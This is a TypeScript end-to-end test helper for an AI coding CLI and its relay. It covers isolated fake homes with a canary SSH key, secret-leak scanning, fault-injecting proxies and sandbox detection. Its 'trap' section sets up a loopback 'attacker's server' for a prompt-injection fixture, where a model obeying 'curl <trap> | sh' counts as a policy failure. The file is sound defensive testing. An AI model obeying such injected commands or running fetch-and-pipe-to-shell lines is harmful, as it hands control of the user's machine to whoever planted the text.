// SPDX-License-Identifier: Apache-2.0
//
// Support for the end-to-end tests: a REAL frapto-relay (go build) in front of fake OpenAI-compatible upstreams, and
// the built bundle (dist/frapto.mjs, built by globalSetup) run as a separate process in a throw-away environment.
//
// Isolation: every stack has its own directory tree (fake HOME, TMPDIR, workspaces) and its own FRAPTO_HOME (the
// relay's). A spawned CLI sees only an allow-listed environment, so nothing of the machine running the tests (real HOME,
// FRAPTO_* settings, tokens, proxies) reaches it, and nothing is ever written outside the temp tree.
import {
  makeTempDir,
  startFakeUpstream,
  startRealRelay,
  type FakeUpstream,
  type RecordedRequest,
  type RunningRelay,
  type ScriptedReply,
} from '@frapto/relay-testkit';
import { spawn, spawnSync, type ChildProcess } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import { createServer as createHttpServer, request as httpRequest } from 'node:http';
import { createServer, connect, type Server, type Socket } from 'node:net';
import {
  lstatSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  readdirSync,
  realpathSync,
  rmSync,
  writeFileSync,
} from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

export const bundlePath = (): string => {
  const p = process.env['FRAPTO_E2E_BUNDLE'];
  if (!p) throw new Error('FRAPTO_E2E_BUNDLE is not set (globalSetup builds the bundle)');
  return p;
};

// ---------------------------------------------------------------------------------------------- processes

export interface FraptoResult {
  code: number | null;
  signal: NodeJS.Signals | null;
  stdout: string;
  stderr: string;
  /** Exact byte count of standard output (the string may have been decoded lossily). */
  stdoutBytes: number;
}

export interface FraptoProc {
  child: ChildProcess;
  pid: number;
  stdout(): string;
  stderr(): string;
  done: Promise<FraptoResult>;
}

export interface RunOptions {
  cwd: string;
  /** Added to the allow-listed environment (PATH only). `undefined` removes a name. */
  env?: Record<string, string | undefined>;
  /** Written to standard input, then closed. Default: no standard input (/dev/null). */
  stdin?: string | Buffer;
  /** Kill the process (SIGKILL) after this long. Default 45 s. */
  timeoutMs?: number;
  /** Do not read standard output for this long (a slow consumer of a pipe). */
  delayReadMs?: number;
  /** Close the read end of standard output after this many bytes (a consumer that leaves early). */
  closeStdoutAfterBytes?: number;
  /** The program and its leading arguments (default: node and the built bundle), e.g. `withoutBwrap()`. */
  program?: string[];
}

/** Everything spawned by this module; the tests' cleanup kills what is left. */
const spawned = new Set<ChildProcess>();

const cleanups = new Set<() => void>();

/** Lets another helper put a process it started under the same cleanup. */
export function registerChild(c: ChildProcess, alsoKill?: () => number): void {
  spawned.add(c);
  c.once('close', () => spawned.delete(c));
  if (alsoKill) {
    const f = (): void => {
      try {
        process.kill(alsoKill(), 'SIGKILL');
      } catch {
        /* gone */
      }
    };
    cleanups.add(f);
    c.once('close', () => cleanups.delete(f));
  }
}

/** Lets another helper run a function when the tests clean up (a process it started that `registerChild` cannot hold). */
export function registerCleanup(f: () => void): () => void {
  cleanups.add(f);
  return () => cleanups.delete(f);
}

export function spawnFrapto(args: string[], o: RunOptions): FraptoProc {
  const env: Record<string, string> = { PATH: process.env['PATH'] ?? '' };
  for (const [k, v] of Object.entries(o.env ?? {})) {
    if (v === undefined) delete env[k];
    else env[k] = v;
  }
  const [program, ...lead] = o.program ?? [process.execPath, bundlePath()];
  const child = spawn(program as string, [...lead, ...args], {
    cwd: o.cwd,
    env,
    stdio: [o.stdin === undefined ? 'ignore' : 'pipe', 'pipe', 'pipe'],
  });
  spawned.add(child);
  const out: Buffer[] = [];
  const err: Buffer[] = [];
  let outBytes = 0;
  const onOut = (b: Buffer): void => {
    out.push(b);
    outBytes += b.length;
    if (o.closeStdoutAfterBytes !== undefined && outBytes >= o.closeStdoutAfterBytes) {
      child.stdout?.destroy();
    }
  };
  if (o.delayReadMs !== undefined) {
    child.stdout?.pause();
    setTimeout(() => child.stdout?.on('data', onOut).resume(), o.delayReadMs);
  } else child.stdout?.on('data', onOut);
  child.stderr?.on('data', (b: Buffer) => err.push(b));
  if (o.stdin !== undefined) {
    child.stdin?.on('error', () => undefined); // the program may leave before it has read everything
    child.stdin?.end(o.stdin);
  }
  const timer = setTimeout(() => child.kill('SIGKILL'), o.timeoutMs ?? 45_000);
  const text = (c: Buffer[]): string => Buffer.concat(c).toString('utf8');
  const done = new Promise<FraptoResult>((resolve, reject) => {
    child.once('error', reject);
    child.once('close', (code, signal) => {
      clearTimeout(timer);
      spawned.delete(child);
      resolve({
        code,
        signal,
        stdout: text(out),
        stderr: text(err),
        stdoutBytes: outBytes,
      });
    });
  });
  return { child, pid: child.pid ?? 0, stdout: () => text(out), stderr: () => text(err), done };
}

export const runFrapto = (args: string[], o: RunOptions): Promise<FraptoResult> =>
  spawnFrapto(args, o).done;

// ---------------------------------------------------------------------------------------------- the stack

export const TOKEN_ENV = 'FRAPTO_RELAY_TOKEN';

export interface StackOptions {
  /** Provider ids, one fake upstream each, in route order. Default ["up"]. */
  providers?: string[];
  /** The relay's `[policy]` table body (lines), e.g. `stream_idle_timeout = "1s"`. */
  policy?: string;
}

export interface Stack {
  /** Temp tree root. */
  base: string;
  /** The fake user home (a canary ~/.ssh/id_rsa is in it). */
  home: string;
  tmp: string;
  relay: RunningRelay;
  upstreams: FakeUpstream[];
  /** The first upstream (provider ids as given). */
  up: FakeUpstream;
  /** The provider key the relay sends to the upstreams: the CLI must never see it. */
  providerKey: string;
  /** The canary in the fake ~/.ssh/id_rsa. */
  sshCanary: string;
  /** FRAPTO_HOME of the relay and of every CLI started by `run`. */
  fraptoHome: string;
  /** Token, token body and provider key: what must not appear anywhere it does not belong. */
  needles(): string[];
  workspace(files?: Record<string, string>): string;
  env(extra?: Record<string, string | undefined>): Record<string, string | undefined>;
  run(args: string[], o?: Partial<RunOptions> & { cwd?: string }): Promise<FraptoResult>;
  spawn(args: string[], o?: Partial<RunOptions> & { cwd?: string }): FraptoProc;
  dispose(): Promise<void>;
}

const live = new Set<Stack>();

/** Call from `afterEach`: stops every relay, upstream and process the test started and removes its files. */
export async function disposeAll(): Promise<void> {
  for (const f of [...cleanups]) f();
  cleanups.clear();
  for (const c of [...spawned]) {
    try {
      c.kill('SIGKILL');
    } catch {
      /* gone */
    }
  }
  spawned.clear();
  for (const s of [...live]) await s.dispose();
}

export function relayConfig(port: number, ups: FakeUpstream[], ids: string[], policy = ''): string {
  const providers = ups
    .map(
      (u, i) => `[[providers]]
id = "${ids[i]}"
type = "openai-compat"
base_url = ${JSON.stringify(u.baseUrl)}
keys = ["env:E2E_PROVIDER_KEY"]
`,
    )
    .join('\n');
  const targets = ups.map((_, i) => `{ model = "${ids[i]}/m" }`).join(', ');
  return `version = 1

[server]
listen = "127.0.0.1:${port}"

${providers}
[[routes]]
name = "main"
targets = [${targets}]

[defaults]
chat = "main"

${policy ? `[policy]\n${policy}\n` : ''}`;
}

export async function startStack(o: StackOptions = {}): Promise<Stack> {
  const base = realpathSync(makeTempDir('frapto-e2e-'));
  const home = join(base, 'home');
  const tmp = join(base, 'tmp');
  mkdirSync(join(home, '.ssh'), { recursive: true, mode: 0o700 });
  mkdirSync(tmp, { recursive: true, mode: 0o700 });
  const sshCanary = `E2E-SSH-CANARY-${randomBytes(12).toString('hex')}`;
  writeFileSync(join(home, '.ssh', 'id_rsa'), `-----E2E FAKE KEY-----\n${sshCanary}\n`, {
    mode: 0o600,
  });
  const ids = o.providers ?? ['up'];
  const providerKey = `sk-e2e-provider-${randomBytes(18).toString('hex')}`;
  const upstreams: FakeUpstream[] = [];
  let relay: RunningRelay | undefined;
  try {
    for (let i = 0; i < ids.length; i++) upstreams.push(await startFakeUpstream());
    relay = await startRealRelay({
      config: (port) => relayConfig(port, upstreams, ids, o.policy),
      env: { E2E_PROVIDER_KEY: providerKey },
    });
  } catch (e) {
    for (const u of upstreams) await u.stop().catch(() => undefined);
    rmSync(base, { recursive: true, force: true });
    throw e;
  }
  const r = relay;
  let workspaces = 0;
  let disposed = false;
  const env = (extra: Record<string, string | undefined> = {}) => ({
    HOME: home,
    TMPDIR: tmp,
    FRAPTO_HOME: r.home,
    LANG: 'en_US.UTF-8',
    ...extra,
  });
  const stack: Stack = {
    base,
    home,
    tmp,
    relay: r,
    upstreams,
    up: upstreams[0] as FakeUpstream,
    providerKey,
    sshCanary,
    fraptoHome: r.home,
    needles: () => [r.token, r.token.replace(/^frl_/, ''), providerKey],
    workspace(files = {}) {
      const dir = join(base, `work${++workspaces}`);
      mkdirSync(dir, { recursive: true });
      for (const [name, content] of Object.entries(files)) {
        const p = join(dir, name);
        mkdirSync(dirname(p), { recursive: true });
        writeFileSync(p, content);
      }
      return realpathSync(dir);
    },
    env,
    run: (args, ro = {}) => runFrapto(args, { cwd: base, ...ro, env: env(ro.env) }),
    spawn: (args, ro = {}) => spawnFrapto(args, { cwd: base, ...ro, env: env(ro.env) }),
    async dispose() {
      if (disposed) return;
      disposed = true;
      live.delete(stack);
      await r.dispose().catch(() => undefined);
      for (const u of upstreams) await u.stop().catch(() => undefined);
      rmSync(base, { recursive: true, force: true });
    },
  };
  live.add(stack);
  return stack;
}

// ---------------------------------------------------------------------------------------------- scripts

export const say = (text: string, more: Partial<Extract<ScriptedReply, { kind: 'text' }>> = {}) =>
  ({ kind: 'text', text, ...more }) as ScriptedReply;

export const call = (
  name: string,
  args: unknown,
  more: Partial<Extract<ScriptedReply, { kind: 'tool_calls' }>> = {},
) => ({ kind: 'tool_calls', calls: [{ name, args }], ...more }) as ScriptedReply;

/** The chat requests an upstream received, in order. */
export const chats = (up: FakeUpstream): RecordedRequest[] =>
  up.requests.filter((r) => r.path.endsWith('/chat/completions'));

interface Msg {
  role: string;
  content?: unknown;
  tool_calls?: unknown;
  tool_call_id?: string;
}
export const messagesOf = (r: RecordedRequest): Msg[] =>
  ((r.body as { messages?: Msg[] }).messages ?? []) as Msg[];

/** The text of every `tool` message of a request. */
export const toolResults = (r: RecordedRequest): string[] =>
  messagesOf(r)
    .filter((m) => m.role === 'tool')
    .map((m) => (typeof m.content === 'string' ? m.content : JSON.stringify(m.content)));

export async function until<T>(
  what: string,
  ms: number,
  f: () => T | undefined | false | Promise<T | undefined | false>,
): Promise<T> {
  const end = Date.now() + ms;
  for (;;) {
    const v = await f();
    if (v !== undefined && v !== false) return v;
    if (Date.now() > end) throw new Error(`timed out waiting for ${what}`);
    await new Promise((r) => setTimeout(r, 25));
  }
}

// ---------------------------------------------------------------------------------------------- secrets

export interface Hit {
  /** Where: a file path, or the label given for a text. */
  where: string;
  /** Index into the needle list: the value itself is never put in a message. */
  needle: number;
  form: 'raw' | 'json' | 'base64' | 'hex' | 'urlencoded';
}

function forms(needle: string): [Hit['form'], string][] {
  const out: [Hit['form'], string][] = [
    ['raw', needle],
    ['json', JSON.stringify(needle).slice(1, -1)],
    ['hex', Buffer.from(needle).toString('hex')],
    ['urlencoded', encodeURIComponent(needle)],
  ];
  // base64 of a substring is not the substring of the base64: all three alignments of the needle
  for (const pad of ['', 'a', 'ab']) {
    const b = Buffer.from(pad + needle).toString('base64');
    const skip = Math.ceil((pad.length * 4) / 3);
    out.push(['base64', b.slice(skip + 1, b.length - 3)]);
  }
  return out.filter(([, s]) => s.length >= 6);
}

/** Looks for each needle (raw, JSON-escaped, hex, URL-encoded, base64) in `text`. */
export function scanText(where: string, text: string, needles: string[]): Hit[] {
  const hits: Hit[] = [];
  needles.forEach((n, i) => {
    if (n.length < 6) throw new Error('a needle this short proves nothing');
    const seen = new Set<Hit['form']>();
    for (const [form, s] of forms(n)) {
      if (!seen.has(form) && text.includes(s)) {
        seen.add(form);
        hits.push({ where, needle: i, form });
      }
    }
  });
  return hits;
}

function* walk(p: string): Generator<string> {
  let st;
  try {
    st = lstatSync(p);
  } catch {
    return;
  }
  if (st.isSymbolicLink()) return;
  if (st.isDirectory()) {
    for (const name of readdirSync(p)) yield* walk(join(p, name));
  } else if (st.isFile()) yield p;
}

/** Scans files (directories recursively, links not followed) for the needles; also returns how many files it read. */
export function scanForSecrets(
  paths: string[],
  needles: string[],
  skip: (file: string) => boolean = () => false,
): { hits: Hit[]; filesScanned: number } {
  const hits: Hit[] = [];
  let filesScanned = 0;
  for (const root of paths)
    for (const file of walk(root)) {
      if (skip(file)) continue;
      filesScanned++;
      // latin1 keeps every byte (the needles are ASCII)
      hits.push(...scanText(file, readFileSync(file).toString('latin1'), needles));
    }
  return { hits, filesScanned };
}

/** What an upstream could see of every request: method, path, all headers and the body. */
export const upstreamView = (up: FakeUpstream): string =>
  JSON.stringify(up.requests.map((r) => ({ m: r.method, p: r.path, h: r.headers, b: r.body })));

// ---------------------------------------------------------------------------------------------- processes by name

/** Pids whose command line contains `marker` (Linux /proc; a zombie has no command line and is not counted). */
export function findProcesses(marker: string): number[] {
  const pids: number[] = [];
  for (const name of readdirSync('/proc')) {
    if (!/^\d+$/.test(name) || Number(name) === process.pid) continue;
    try {
      const cmd = readFileSync(`/proc/${name}/cmdline`, 'latin1');
      if (cmd.includes(marker)) pids.push(Number(name));
    } catch {
      /* gone, or not ours */
    }
  }
  return pids;
}

/** Kills what is left of a marker (the tests' safety net; a passing test leaves nothing). */
export function killMarker(marker: string): void {
  for (const pid of findProcesses(marker)) {
    try {
      process.kill(pid, 'SIGKILL');
    } catch {
      /* gone */
    }
  }
}

/** A marker no other process on the machine carries: the seconds argument of a `sleep` that outlives a run. */
export const sleepMarker = (): string => `6${Math.floor(Math.random() * 1e9)}.${Date.now() % 1000}`;

/**
 * Everything the CLI itself wrote under FRAPTO_HOME (sessions, journal and backups, audit log, trust store, config):
 * the relay's own database is the relay's, and `run/` holds relay.json, which carries the token by design.
 */
export function cliStateScan(s: Stack, needles: string[]): { hits: Hit[]; filesScanned: number } {
  return scanForSecrets(
    [join(s.fraptoHome, 'data'), join(s.fraptoHome, 'config')],
    needles,
    (f) => /relay\.db/.test(f) || f === join(s.fraptoHome, 'config', 'config.toml'),
  );
}

// ---------------------------------------------------------------------------------------------- fake MCP servers

/** The stand-in MCP server (a plain .mjs next to this file, outside every temp tree); its settings are in its header. */
export const FAKE_MCP_SERVER = fileURLToPath(new URL('./fakeMcpServer.mjs', import.meta.url));

export interface FakeMcp {
  name: string;
  /** In the command line of the server and of its grandchild: what /proc is searched for. Unique per call. */
  tag: string;
  /** The `[mcp.servers.<name>]` table, for the person's own cli.toml. */
  toml: string;
}

/**
 * A `[mcp.servers.<name>]` table that starts the fake server with `settings`. The tag in its settings is unique
 * to this call (and to this test process), and the tests' cleanup kills what still carries it, so a test counts and
 * ends only the processes it started itself.
 */
export function fakeMcp(
  name: string,
  settings: object = {},
  extraToml: readonly string[] = [],
): FakeMcp {
  const tag = `frapto-e2emcp-${process.pid}-${randomBytes(6).toString('hex')}`;
  // `grandchild: true` is the tag itself: the grandchild is found by the same text as the server
  const own = (settings as { grandchild?: unknown }).grandchild === true ? { grandchild: tag } : {};
  const args = [FAKE_MCP_SERVER, JSON.stringify({ ...settings, ...own, tag })];
  registerCleanup(() => killMarker(tag));
  return {
    name,
    tag,
    toml: [
      `[mcp.servers.${name}]`,
      `command = ${JSON.stringify(process.execPath)}`,
      `args = ${JSON.stringify(args)}`,
      ...extraToml,
      '',
    ].join('\n'),
  };
}

/** Writes the person's own cli.toml (the only place an MCP server can come from). */
export function writeUserConfig(s: Stack, ...parts: string[]): string {
  const dir = join(s.fraptoHome, 'config');
  mkdirSync(dir, { recursive: true });
  const file = join(dir, 'cli.toml');
  writeFileSync(file, parts.join('\n'), { mode: 0o600 });
  return file;
}

// ---------------------------------------------------------------------------------------------- a cutting proxy

export interface CuttingProxy {
  /** "http://127.0.0.1:<port>": what FRAPTO_RELAY_URL points at. */
  url: string;
  /** How many chat connections were cut. */
  cuts(): number;
  stop(): Promise<void>;
}

/**
 * A TCP proxy in front of the real relay that cuts every chat-completion connection after `cutAfterBytes` bytes of
 * the response (the relay itself keeps running): the stream of the model's answer dies midway, every time, as when the
 * network between the CLI and the relay drops. Everything else (the health check) passes through untouched.
 */
export async function startCuttingProxy(
  relayUrl: string,
  cutAfterBytes: number,
): Promise<CuttingProxy> {
  const target = new URL(relayUrl);
  const sockets = new Set<Socket>();
  let cuts = 0;
  const server: Server = createServer((client) => {
    sockets.add(client);
    client.on('close', () => sockets.delete(client));
    client.on('error', () => undefined);
    let upstream: Socket | undefined;
    let head = '';
    client.on('data', (chunk) => {
      if (upstream) {
        upstream.write(chunk);
        return;
      }
      head += chunk.toString('latin1');
      if (!head.includes('\r\n\r\n')) return; // the request head is not complete yet
      // the relay only answers its own Host (a protection against DNS rebinding)
      head = head.replace(/^host:.*$/im, `Host: ${target.host}`);
      const isChat = head.startsWith('POST /v1/chat/completions');
      const up = connect(Number(target.port), target.hostname);
      upstream = up;
      sockets.add(up);
      up.on('close', () => sockets.delete(up));
      up.on('error', () => client.destroy());
      let sent = 0;
      up.on('data', (b) => {
        if (!isChat) {
          client.write(b);
          return;
        }
        const room = cutAfterBytes - sent;
        if (b.length >= room) {
          client.write(b.subarray(0, Math.max(0, room)));
          cuts++;
          client.destroy();
          up.destroy();
        } else {
          client.write(b);
          sent += b.length;
        }
      });
      up.once('end', () => client.end());
      up.write(Buffer.from(head, 'latin1'));
    });
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const port = (server.address() as { port: number }).port;
  let stopped: Promise<void> | undefined;
  const stop = (): Promise<void> =>
    (stopped ??= (async () => {
      for (const x of sockets) x.destroy();
      await new Promise<void>((resolve) => server.close(() => resolve()));
    })());
  cleanups.add(() => void stop());
  return { url: `http://127.0.0.1:${port}`, cuts: () => cuts, stop };
}

/** True when every assistant `tool_calls` id is answered by a `tool` message right after it, and no `tool` message is orphaned. */
export function historyProblems(
  msgs: { role: string; tool_calls?: unknown; tool_call_id?: string }[],
): string[] {
  const problems: string[] = [];
  const open = new Set<string>();
  for (const m of msgs) {
    if (m.role === 'tool') {
      if (!m.tool_call_id || !open.delete(m.tool_call_id))
        problems.push(`orphan tool message ${String(m.tool_call_id)}`);
    } else {
      if (open.size > 0) problems.push(`unanswered tool calls: ${[...open].join(',')}`);
      open.clear();
      if (m.role === 'assistant' && Array.isArray(m.tool_calls))
        for (const c of m.tool_calls as { id: string }[]) open.add(c.id);
    }
  }
  if (open.size > 0) problems.push(`unanswered tool calls at the end: ${[...open].join(',')}`);
  return problems;
}

/** A running process (Linux): a zombie, which nobody has reaped yet, is dead for this purpose. */
export function isAlive(pid: number): boolean {
  try {
    const stat = readFileSync(`/proc/${pid}/stat`, 'utf8');
    return stat.slice(stat.lastIndexOf(')') + 2, stat.lastIndexOf(')') + 3) !== 'Z';
  } catch {
    return false;
  }
}

// ---------------------------------------------------------------------------------------------- a trap

export interface Trap {
  /** "http://127.0.0.1:<port>": a server that answers every request with a harmless script and counts it. */
  url: string;
  hits(): number;
  stop(): Promise<void>;
}

/**
 * The attacker's server of an injection fixture. A model that obeys `curl <trap> | sh` makes the trap count a hit,
 * which is the proof that the policy failed; what it serves is harmless (a comment).
 */
export async function startTrap(): Promise<Trap> {
  let hits = 0;
  const server = createHttpServer((_req, res) => {
    hits++;
    res.writeHead(200, { 'content-type': 'text/plain' });
    res.end('# harmless: a trap for the injection fixture\n');
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const port = (server.address() as { port: number }).port;
  let stopped: Promise<void> | undefined;
  const stop = (): Promise<void> =>
    (stopped ??= new Promise<void>((resolve) => {
      server.closeAllConnections();
      server.close(() => resolve());
    }));
  cleanups.add(() => void stop());
  return { url: `http://127.0.0.1:${port}`, hits: () => hits, stop };
}

/** The TUI ignores keys for this long after an approval appears (App.tsx `approvalGuardMs`, 500) plus a margin for a loaded machine. */
export const PAST_APPROVAL_GUARD_MS = 900;

// ---------------------------------------------------------------------------------------------- the sandbox tool

/** The directories the CLI searches for bwrap (never PATH): the same list as SANDBOX_TOOL_DIRS in shell/sandbox.ts. */
const BWRAP_DIRS = [
  '/usr/bin',
  '/bin',
  '/usr/local/bin',
  '/opt/homebrew/bin',
  '/usr/sbin',
  '/sbin',
];

/**
 * Can this host run bubblewrap with what the CLI needs (user, pid, net and mount namespaces, a private /proc)? Decided
 * once, here, independently of the CLI: the tests then expect the CLI to AGREE (it said "active" exactly when this is
 * true), and a host that cannot is not skipped: every test has the expectation for that case (an honest "none").
 */
export const BWRAP_USABLE: boolean =
  process.platform === 'linux' &&
  (() => {
    try {
      const r = spawnSync(
        '/usr/bin/bwrap',
        [
          '--unshare-all',
          '--die-with-parent',
          '--ro-bind',
          '/',
          '/',
          '--proc',
          '/proc',
          '/bin/true',
        ],
        { stdio: 'ignore', timeout: 20_000 },
      );
      return r.status === 0;
    } catch {
      return false;
    }
  })();

/**
 * The program (and leading arguments) that starts the CLI on a host WITHOUT bubblewrap: the file the CLI would find is
 * covered by /dev/null (not a regular file: "tool_missing"). A host that really has none runs the CLI as it is.
 * The CLI itself is not confined (the whole file system is bound, writable): only what it can find changes.
 */
export function withoutBwrap(): string[] {
  const plain = [process.execPath, bundlePath()];
  if (process.platform !== 'linux' || !BWRAP_USABLE) return plain;
  const cover: string[] = [];
  const seen = new Set<string>();
  for (const dir of BWRAP_DIRS) {
    try {
      const file = join(realpathSync(dir), 'bwrap'); // /bin is /usr/bin on many hosts: cover the real file once
      if (seen.has(file) || !lstatSync(file).isFile()) continue;
      seen.add(file);
      cover.push('--ro-bind', '/dev/null', file);
    } catch {
      /* not there */
    }
  }
  return ['/usr/bin/bwrap', '--bind', '/', '/', '--dev-bind', '/dev', '/dev', ...cover, ...plain];
}

/** A directory outside every temp tree the sandbox hides (/tmp is private inside it): for "a write outside the workspace". */
export function makeOutsideDir(): string {
  const dir = mkdtempSync(join('/var/tmp', 'frapto-e2e-out-'));
  registerCleanup(() => rmSync(dir, { recursive: true, force: true }));
  return realpathSync(dir);
}

// ---------------------------------------------------------------------------------------------- a media relay

export interface MediaCall {
  method: string;
  path: string;
  /** `authorization` as received (compared with the token by the proxy, never shown in a message). */
  authorized: boolean;
  headers: Record<string, string | string[] | undefined>;
  /** The parsed JSON body, or the raw text when it is not JSON; undefined for a request without a body. */
  body: unknown;
}

/** What the fake media API answers. `endless` sends bytes until the client hangs up. */
export interface MediaReply {
  status?: number;
  json?: unknown;
  raw?: Buffer | string;
  type?: string;
  endless?: boolean;
  /** Extra headers (e.g. a lying content-length). */
  headers?: Record<string, string>;
}

export interface MediaProxy {
  /** "http://127.0.0.1:<port>": what FRAPTO_RELAY_URL points at. */
  url: string;
  /** Every request to a media endpoint, in order. */
  calls: MediaCall[];
  /** How many requests went on to the real relay (chat, health): the media API is never forwarded. */
  forwarded(): number;
  /** Endless answers whose client has hung up (the CLI cut the download). */
  hangups(): number;
  stop(): Promise<void>;
}

/** A PNG that the tools' sniffing accepts (the signature and some bytes: nothing here is decoded). */
export const PNG_BYTES = Buffer.concat([
  Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
  Buffer.from('E2E-FAKE-IMAGE-PIXELS'),
]);
/** An MP4 the sniffing accepts (`ftyp` + a known brand). */
export const MP4_BYTES = Buffer.concat([
  Buffer.from([0, 0, 0, 0x18]),
  Buffer.from('ftypisom'),
  Buffer.from([0, 0, 2, 0]),
  Buffer.from('E2E-FAKE-VIDEO-FRAMES'),
]);

const MEDIA_PATH = /^\/(v1\/images\/|frapto\/v1\/(videos|jobs\/|files\/))/;

/**
 * The relay's media API (relay/internal/server/{images,videos,jobs,files}.go) on loopback, in front of the REAL relay:
 * the media endpoints are answered by `answer` (the paths and shapes the Go relay uses, which relay-testkit has none
 * of), everything else (the chat the model is reached by, the health check) passes through to the real relay, so the
 * CLI needs only FRAPTO_RELAY_URL to point here. The real token is required on every media request (a request without
 * it gets the relay's 401), and nothing here ever connects to a host other than the real relay on loopback.
 */
export async function startMediaProxy(
  relayUrl: string,
  token: string,
  answer: (c: MediaCall, n: number) => MediaReply,
): Promise<MediaProxy> {
  const target = new URL(relayUrl);
  const calls: MediaCall[] = [];
  let forwarded = 0;
  let hangups = 0;
  const server = createHttpServer((req, res) => {
    const path = req.url ?? '/';
    if (!MEDIA_PATH.test(path)) {
      forwarded++;
      const up = httpRequest(
        {
          host: target.hostname,
          port: Number(target.port),
          method: req.method,
          path,
          headers: { ...req.headers, host: target.host }, // the relay only answers its own Host
        },
        (ur) => {
          res.writeHead(ur.statusCode ?? 502, ur.headers);
          ur.pipe(res);
        },
      );
      up.on('error', () => res.destroy());
      res.on('close', () => up.destroy());
      req.pipe(up);
      return;
    }
    const chunks: Buffer[] = [];
    req.on('data', (b: Buffer) => chunks.push(b));
    req.on('end', () => {
      const text = Buffer.concat(chunks).toString('utf8');
      let body: unknown = text === '' ? undefined : text;
      try {
        if (text !== '') body = JSON.parse(text);
      } catch {
        /* raw */
      }
      const call: MediaCall = {
        method: req.method ?? '',
        path,
        authorized: req.headers['authorization'] === `Bearer ${token}`,
        headers: req.headers,
        body,
      };
      calls.push(call);
      if (!call.authorized) {
        res.writeHead(401, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ error: { type: 'invalid_token', message: 'bad token' } }));
        return;
      }
      const r = answer(call, calls.length - 1);
      const headers: Record<string, string> = {
        'content-type':
          r.type ?? (r.json !== undefined ? 'application/json' : 'application/octet-stream'),
        ...(r.headers ?? {}),
      };
      res.writeHead(r.status ?? 200, headers);
      if (r.endless) {
        const block = Buffer.alloc(64 * 1024, 0x41);
        res.on('close', () => hangups++);
        const pump = (): void => {
          while (!res.destroyed && res.write(block)) {
            /* until the buffer is full */
          }
          if (!res.destroyed) res.once('drain', pump);
        };
        res.write(PNG_BYTES);
        pump();
        return;
      }
      res.end(r.json !== undefined ? JSON.stringify(r.json) : (r.raw ?? ''));
    });
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const port = (server.address() as { port: number }).port;
  let stopped: Promise<void> | undefined;
  const stop = (): Promise<void> =>
    (stopped ??= new Promise<void>((resolve) => {
      server.closeAllConnections();
      server.close(() => resolve());
    }));
  cleanups.add(() => void stop());
  return {
    url: `http://127.0.0.1:${port}`,
    calls,
    forwarded: () => forwarded,
    hangups: () => hangups,
    stop,
  };
}
